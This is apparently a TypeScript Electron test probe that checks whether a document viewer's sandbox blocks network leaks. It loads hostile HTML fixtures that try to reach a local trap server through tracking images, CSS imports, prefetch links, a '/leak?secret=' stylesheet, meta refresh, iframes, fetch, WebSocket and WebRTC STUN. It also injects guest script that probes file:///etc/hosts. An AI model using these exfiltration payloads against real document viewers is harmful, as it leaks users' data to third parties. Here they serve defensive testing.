// Electron main of the document viewer isolation probe (doc-viewer-isolation-probe.ts builds and runs it). It uses the
// real isolated session, the real <webview> gate (window/attachMainWindow.ts) and a loopback trap, loads hostile
// documents into a hidden window's <webview>, then also acts from inside the guest's own world (as page script would,
// which the viewer never lets a document run) and prints one JSON result line.
import { app, BrowserWindow, protocol, session, webContents } from "electron";
import { createSocket } from "node:dgram";
import { createServer, type Socket } from "node:net";
import { join } from "node:path";
import { buildDocViewerDocument } from "@goat2/client/doc-viewer-sandbox";
import {
  createDocViewerIsolation,
  type DocViewerContentsLike,
  type DocViewerSessionLike,
} from "../src/security/docViewerIsolation.ts";
import { DOC_VIEWER_CUSTOM_SCHEME, DOC_VIEWER_PARTITION } from "../src/security/docViewerScheme.ts";
import { attachPreviewWebviews } from "../src/window/attachMainWindow.ts";

const scratch = process.env.DOC_VIEWER_PROBE_DIR ?? "";
if (scratch === "") throw new Error("DOC_VIEWER_PROBE_DIR is required");
app.setPath("userData", join(scratch, "user-data"));
app.setPath("sessionData", join(scratch, "session-data"));
protocol.registerSchemesAsPrivileged([DOC_VIEWER_CUSTOM_SCHEME]);

const sleep = (ms: number) => new Promise((resolve) => setTimeout(resolve, ms));

async function startTrap() {
  const counters = { tcp: 0, udp: 0, lines: [] as string[] };
  const sockets = new Set<Socket>();
  const tcp = createServer((socket) => {
    counters.tcp += 1;
    sockets.add(socket);
    socket.once("data", (chunk) => {
      counters.lines.push(chunk.toString("latin1").split("\r\n", 1)[0] ?? "");
      socket.end("HTTP/1.1 204 No Content\r\nConnection: close\r\n\r\n");
    });
    socket.on("error", () => undefined);
    socket.on("close", () => sockets.delete(socket));
  });
  const udp = createSocket("udp4");
  udp.on("message", () => void (counters.udp += 1));
  const udpPort = await new Promise<number>((resolve) => udp.bind(0, "127.0.0.1", () => resolve(udp.address().port)));
  const tcpPort = await new Promise<number>((resolve) =>
    tcp.listen(0, "127.0.0.1", () => resolve((tcp.address() as { port: number }).port)),
  );
  return {
    tcpPort,
    udpPort,
    counters,
    reset: () => Object.assign(counters, { tcp: 0, udp: 0, lines: [] }),
    close: () => {
      for (const socket of sockets) socket.destroy();
      tcp.close();
      udp.close();
    },
  };
}

async function run(): Promise<unknown> {
  const trap = await startTrap();
  const http = "http://127.0.0.1:" + trap.tcpPort;
  const stun = "stun:127.0.0.1:" + trap.udpPort;
  const logs: string[] = [];
  const events: unknown[] = [];
  const owner = new BrowserWindow({
    show: false,
    width: 900,
    height: 700,
    webPreferences: { contextIsolation: true, sandbox: true, nodeIntegration: false, webviewTag: true },
  });
  const ownerId = owner.webContents.id;
  const isolation = createDocViewerIsolation({
    fromPartition: (partition) => session.fromPartition(partition) as unknown as DocViewerSessionLike,
    fromId: (id) => {
      const contents = webContents.fromId(id);
      if (contents === undefined) return undefined;
      if (id !== ownerId) return contents as unknown as DocViewerContentsLike;
      return {
        ...(contents as unknown as DocViewerContentsLike),
        id,
        isDestroyed: () => contents.isDestroyed(),
        send: (_channel: string, payload: unknown) => void events.push(payload),
      } as DocViewerContentsLike;
    },
    log: (line) => logs.push(line),
  });
  const claims: boolean[] = [];
  let tabHooks = 0;
  attachPreviewWebviews(owner, {
    guestPreload: join(scratch, "no-preload.cjs"),
    log: (line) => logs.push(line),
    browserSessions: { isPartition: () => false, getSessionByPartition: () => undefined },
    installGuestContextMenu: () => void (tabHooks += 1),
    previewManager: { setMainWindow: () => undefined, prepareWebview: () => void (tabHooks += 1) },
    docViewer: () => ({
      admit: (id, prefs, params) => isolation.admit(id, prefs, params),
      claim: (id, guest) => {
        const claimed = isolation.claim(id, guest as unknown as DocViewerContentsLike);
        claims.push(claimed && (guest as Electron.WebContents).session === (isolation.session as unknown));
        return claimed;
      },
    }),
  });
  await owner.loadURL("data:text/html,<!doctype html><body style='margin:0'></body>");
  const other = isolation.open(owner.webContents as unknown as DocViewerContentsLike, buildDocViewerDocument("<p>other</p>"));

  const doc = (head: string, body: string) =>
    "<!doctype html><html><head><title>Report</title>" + head + "</head><body><h1>Quarterly report</h1><p>Revenue grew.</p>" + body + "</body></html>";
  const fixtures: Record<string, string> = {
    image: doc("", '<img src="' + http + '/pixel.png">'),
    "css-import": doc("<style>@import url(" + http + "/theme.css);</style>", ""),
    "link-hints": doc('<link rel="icon" href="' + http + '/favicon.ico"><link rel="preconnect" href="' + http + '/">', ""),
    "stylesheet-rels": doc(
      '<link rel="stylesheet prerender" href="' + http + '/leak?secret=hunter2"><link rel="STYLESHEET DNS-PREFETCH" href="' + http + '/b">' +
        '<link rel="stylesheet preconnect" href="' + http + '/c"><link rel="stylesheet" href="' + http + '/plain.css">',
      "",
    ),
    refresh: doc('<meta http-equiv="refresh" content="0;url=' + http + '/refresh">', ""),
    iframe: doc("", '<iframe src="' + http + '/frame.html"></iframe>'),
    combined: doc(
      "",
      '<img src="' + http + '/pixel.png"><script>fetch("' + http + '/fetch"); new WebSocket("ws://127.0.0.1:' + trap.tcpPort +
        '/socket"); new RTCPeerConnection({ iceServers: [{ urls: "' + stun + '" }] }).createDataChannel("x");</script>',
    ),
  };
  const results: Record<string, unknown> = {};
  for (const [name, html] of Object.entries(fixtures)) {
    trap.reset();
    events.length = 0;
    const url = isolation.open(owner.webContents as unknown as DocViewerContentsLike, buildDocViewerDocument(html));
    if (url === null) throw new Error("open refused " + name);
    const guestId = (await owner.webContents.executeJavaScript(
      "new Promise((resolve, reject) => { const w = document.createElement('webview'); w.setAttribute('partition', " +
        JSON.stringify(DOC_VIEWER_PARTITION) + "); w.setAttribute('src', " + JSON.stringify(url) +
        "); w.style.cssText = 'display:flex;width:800px;height:600px'; w.addEventListener('did-finish-load', () => resolve(w.getWebContentsId()), { once: true });" +
        " w.addEventListener('did-fail-load', (e) => reject(new Error('fail ' + e.errorCode)), { once: true }); document.body.replaceChildren(w); setTimeout(() => reject(new Error('timeout')), 15000); })",
    )) as number;
    const guest = webContents.fromId(guestId);
    if (guest === undefined) throw new Error("no guest " + name);
    await sleep(2500);
    const before = { tcp: trap.counters.tcp, udp: trap.counters.udp, lines: [...trap.counters.lines] };
    const inside = (await guest.executeJavaScript(
      "(async () => { const out = { origin: String(self.origin), text: document.body ? document.body.innerText : '', apis: {} };" +
        " for (const n of ['RTCPeerConnection', 'webkitRTCPeerConnection', 'fetch', 'WebSocket', 'XMLHttpRequest', 'open']) out.apis[n] = typeof window[n];" +
        " out.apis.sendBeacon = typeof navigator.sendBeacon;" +
        " out.links = Array.from(document.querySelectorAll('link'), (l) => l.getAttribute('rel'));" +
        " const add = (src) => { const i = document.createElement('img'); i.src = src; document.body.appendChild(i); };" +
        " add(" + JSON.stringify(http + "/late.png") + "); add('file:///etc/hosts'); add('goat2://app/favicon.ico'); add(" + JSON.stringify(other) + ");" +
        " try { const f = document.body.appendChild(document.createElement('iframe')); const P = f.contentWindow && f.contentWindow.RTCPeerConnection; out.childFrameRtc = typeof P;" +
        "   if (P) { const pc = new P({ iceServers: [{ urls: " + JSON.stringify(stun) + " }] }); pc.createDataChannel('x'); await pc.setLocalDescription(await pc.createOffer()); }" +
        " } catch (e) { out.childFrameRtcError = String(e); }" +
        " setTimeout(() => { location.href = " + JSON.stringify(http + "/navigate") + "; }, 0); return out; })()",
    )) as Record<string, unknown>;
    await sleep(3000);
    results[name] = {
      trapBeforeGuestWorld: before,
      trapAfterGuestWorld: { tcp: trap.counters.tcp, udp: trap.counters.udp, lines: [...trap.counters.lines] },
      blockedCount: isolation.blockedCount(url),
      lastEvent: events.at(-1),
      inside,
      guestUrl: guest.getURL(),
    };
    await owner.webContents.executeJavaScript("document.body.replaceChildren()");
    await sleep(200);
  }
  trap.close();
  return { results, claims, tabHooks, refusedLogs: logs.filter((line) => line.startsWith("doc viewer")) };
}

app.on("window-all-closed", () => undefined);
void app.whenReady().then(async () => {
  let code = 0;
  try {
    console.log("DOC_VIEWER_PROBE_RESULT " + JSON.stringify(await run()));
  } catch (error) {
    console.log("DOC_VIEWER_PROBE_ERROR " + String(error instanceof Error ? error.stack : error));
    code = 1;
  }
  app.exit(code);
});
